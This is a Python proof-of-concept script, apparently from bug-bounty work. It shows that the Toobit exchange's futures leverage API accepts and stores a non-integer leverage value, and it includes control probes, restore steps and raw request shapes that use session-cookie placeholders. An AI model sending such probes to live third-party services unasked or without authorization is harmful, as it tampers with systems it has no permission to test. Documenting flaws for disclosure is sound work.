#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Toobit mapi 合约杠杆整数性校验缺失 PoC

现象: POST /capi/v1/futures/account/adjust_leverage 接受 leverage=1.0001
      并持久化到 account_leverage（读面确认）。
对照: leverage=0 / -1 -> 400 code=40001 ; leverage=1e18 -> 400 code=32145
      => 范围/符号校验在位，仅缺整数性校验。

安全约束: 只改杠杆，零下单、零资金；结束必须复原到 L0。
"""
import json
import random
import string
import time

import requests

BASE = "https://mapi.toobit.com"
C_TOKEN = "<会话 c_token（与 Cookie 同值，且为 query 第一个参数）>"
COOKIE = "<全量 Cookie: c_token=...; au_token=...; au_token_v2=...; user_id=...>"
SYMBOL = "BTC-SWAP-USDT"
BIZ = "USDT"
GAP = 3.3  # 单发间隔秒

s = requests.Session()
s.trust_env = False      # 避免环境代理污染直连
s.proxies = {}


def rnd():
    return "qa" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def get_leverage():
    """读面 oracle：杠杆当前值（唯一可信判据）"""
    r = s.get(
        f"{BASE}/capi/v1/futures/account/account_leverage",
        params={
            "c_token": C_TOKEN,
            "r": rnd(),
            "symbol_id": SYMBOL,
            "business_type": BIZ,
        },
        headers={"Cookie": COOKIE},
        timeout=15,
    )
    return r.status_code, r.text


def set_leverage(lev):
    """写面：multipart/form-data（与浏览器一致）"""
    files = {
        "symbol_id": (None, SYMBOL),
        "leverage": (None, str(lev)),
        "business_type": (None, BIZ),
    }
    r = s.post(
        f"{BASE}/capi/v1/futures/account/adjust_leverage",
        params={"c_token": C_TOKEN, "r": rnd()},
        files=files,
        headers={"Cookie": COOKIE},
        timeout=15,
    )
    return r.status_code, r.text


def set_margin_type(mt="CROSS"):
    files = {"margin_type": (None, mt)}
    r = s.post(
        f"{BASE}/capi/v1/futures/account/adjust_type",
        params={"c_token": C_TOKEN, "r": rnd()},
        files=files,
        headers={"Cookie": COOKIE},
        timeout=15,
    )
    return r.status_code, r.text


def main():
    # 1) 基线 L0
    st, body = get_leverage()
    print("[baseline]", st, body)
    base = json.loads(body)[0]
    L0 = base["leverage"]
    MT0 = base["marginType"]
    time.sleep(GAP)

    # 2) 非整数杠杆写入
    st, body = set_leverage("1.0001")
    print("[write 1.0001]", st, body)
    time.sleep(GAP)

    # 3) 回读确认持久化（关键判据）
    st, body = get_leverage()
    print("[readback]", st, body)
    persisted = json.loads(body)[0]["leverage"]
    print("[verdict]", "VULN" if persisted == "1.0001" else "NOT PERSISTED")
    time.sleep(GAP)

    # 4) 对照：范围门仍在
    for probe in ("0", "-1", "1e18"):
        st, body = set_leverage(probe)
        print(f"[ctrl leverage={probe}]", st, body)
        time.sleep(GAP)

    # 5) 复原（必须执行）
    st, body = set_leverage(L0)
    print("[restore leverage]", st, body)
    time.sleep(GAP)
    st, body = set_margin_type(MT0)
    print("[restore marginType]", st, body)
    time.sleep(GAP)
    st, body = get_leverage()
    print("[final]", st, body)
    final = json.loads(body)[0]
    print("[restored]", final["leverage"] == L0 and final["marginType"] == MT0)


if __name__ == "__main__":
    main()


# ------------------------------------------------------------------
# 原始请求形状（抓包/curl 参考）
#
# GET /capi/v1/futures/account/account_leverage?c_token=<ct>&r=qaA28140lev0&symbol_id=BTC-SWAP-USDT&business_type=USDT HTTP/2
# Host: mapi.toobit.com
# Cookie: c_token=<ct>; au_token=...; au_token_v2=...; user_id=...
# -->
# HTTP 200 [{"symbolId":"BTC-SWAP-USDT","leverage":"20","marginType":"CROSS","maxLeverage":"200"}]
#
# POST /capi/v1/futures/account/adjust_leverage?c_token=<ct>&r=qaA28140lev_3 HTTP/2
# Host: mapi.toobit.com
# Cookie: <全量 cookie>
# Content-Type: multipart/form-data; boundary=...
#
# symbol_id=BTC-SWAP-USDT
# leverage=1.0001
# business_type=USDT
# -->
# HTTP 200 {"symbolId":"BTC-SWAP-USDT","leverage":"1.0001"}
#
# GET ...account_leverage... （回读） -->
# HTTP 200 [{"symbolId":"BTC-SWAP-USDT","leverage":"1.0001","marginType":"CROSS","maxLeverage":"200"}]
# ------------------------------------------------------------------
